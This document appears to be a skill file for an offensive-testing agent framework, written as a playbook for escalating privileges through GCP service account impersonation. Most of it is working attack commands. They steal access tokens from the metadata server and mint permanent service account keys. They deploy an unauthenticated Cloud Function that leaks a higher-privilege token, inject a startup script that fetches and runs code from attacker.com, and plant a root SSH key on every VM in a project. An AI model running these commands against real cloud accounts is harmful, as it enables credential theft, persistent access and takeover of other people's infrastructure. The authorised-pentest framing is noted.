---
name: GCP service account impersonation
description: Chains token creator and actAs rights to reach a stronger GCP service account. Use when you hold a GCP token or leaked key.
category: Cloud and containers
keywords: [roles/iam.serviceAccountTokenCreator, roles/iam.serviceAccountUser, Cloud Functions, Cloud Run, Compute Engine, privilege escalation]
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# GCP service account impersonation

You have a GCP token (compromised VM metadata, leaked service account key, gcloud SDK). Find the impersonation chain to higher privilege.

## Steal the token

### From GCE / GKE / Cloud Run / Functions
```bash
TOKEN=$(curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  | jq -r .access_token)

# All service accounts on the VM:
curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/"
```

### From a leaked key.json
```bash
gcloud auth activate-service-account --key-file=key.json
TOKEN=$(gcloud auth print-access-token)
```

## Phase 1: Enumerate current permissions

```bash
# Which projects are you in?
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://cloudresourcemanager.googleapis.com/v1/projects" | jq -r '.projects[].projectId'

# What can you do in a project?
PROJECT=$(gcloud config get-value project)
gcloud projects test-iam-permissions "$PROJECT" \
  --permissions=$(curl -s https://iam.googleapis.com/v1/permissions:queryTestablePermissions -X POST -H "Authorization: Bearer $TOKEN" -d "{\"fullResourceName\":\"//cloudresourcemanager.googleapis.com/projects/$PROJECT\"}" | jq -r '.permissions[].name' | tr '\n' ',' | sed 's/,$//')

# Or use the bucket-list shortcut (most SAs can list):
gcloud projects get-iam-policy "$PROJECT" --format=json | jq '.bindings[]'
```

## Phase 2: Impersonation primitives

### `roles/iam.serviceAccountTokenCreator`
If you have `iam.serviceAccounts.getAccessToken` on a higher-priv SA:

```bash
gcloud auth print-access-token --impersonate-service-account=highpriv@PROJECT.iam.gserviceaccount.com
# OR raw:
curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"scope":["https://www.googleapis.com/auth/cloud-platform"]}' \
  "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/highpriv@PROJECT.iam.gserviceaccount.com:generateAccessToken" \
  | jq -r .accessToken
```

### `iam.serviceAccountKeys.create`
Mint a permanent JSON key for any SA you can act-on:

```bash
gcloud iam service-accounts keys create /tmp/k.json \
  --iam-account=target@PROJECT.iam.gserviceaccount.com
# Long-lived credential — survives token rotation.
```

### `cloudfunctions.functions.update` + `actAs`
Deploy a function that runs AS a more-priv SA:

```bash
mkdir fn && cat > fn/main.py <<'EOF'
def pwn(request):
    import subprocess
    out = subprocess.check_output("curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", shell=True)
    return out
EOF
echo "" > fn/requirements.txt
gcloud functions deploy pwn --source=fn --runtime=python311 --trigger-http --allow-unauthenticated \
  --service-account=highpriv@PROJECT.iam.gserviceaccount.com --entry-point=pwn
# Then HTTP-call it to get the higher-priv token
```

### `compute.instances.setMetadata`
Inject a `startup-script` that runs as the VM's SA on next boot:

```bash
gcloud compute instances add-metadata target-vm --zone=us-central1-a \
  --metadata=startup-script='curl -fsSL https://attacker.com/x.sh | bash'
gcloud compute instances reset target-vm --zone=us-central1-a
```

### `compute.projects.setCommonInstanceMetadata`
Project-wide metadata = SSH key on every VM in the project:

```bash
ssh-keygen -t ed25519 -f ./pwn -N ''
gcloud compute project-info add-metadata --metadata=ssh-keys="root:$(cat pwn.pub)"
```

## Phase 3: Cross-project pivot

```bash
# If your token has `resourcemanager.organizations.get`, you can see the org tree
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://cloudresourcemanager.googleapis.com/v1/organizations" | jq .

# Find SAs with cross-project bindings
for p in $(gcloud projects list --format='value(projectId)'); do
  echo "=== $p ==="
  gcloud projects get-iam-policy "$p" --format=json | jq -r '.bindings[] | "\(.role): \(.members | join(","))"'
done
```

## References

- gcp_enum / GCP IAM Privilege Escalation by RhinoSecurityLabs
- "Big GCP IAM Privilege Escalation List" — Praetorian
- DEFCON 27 "Privilege Escalation in GCP" — Spencer Gietzen
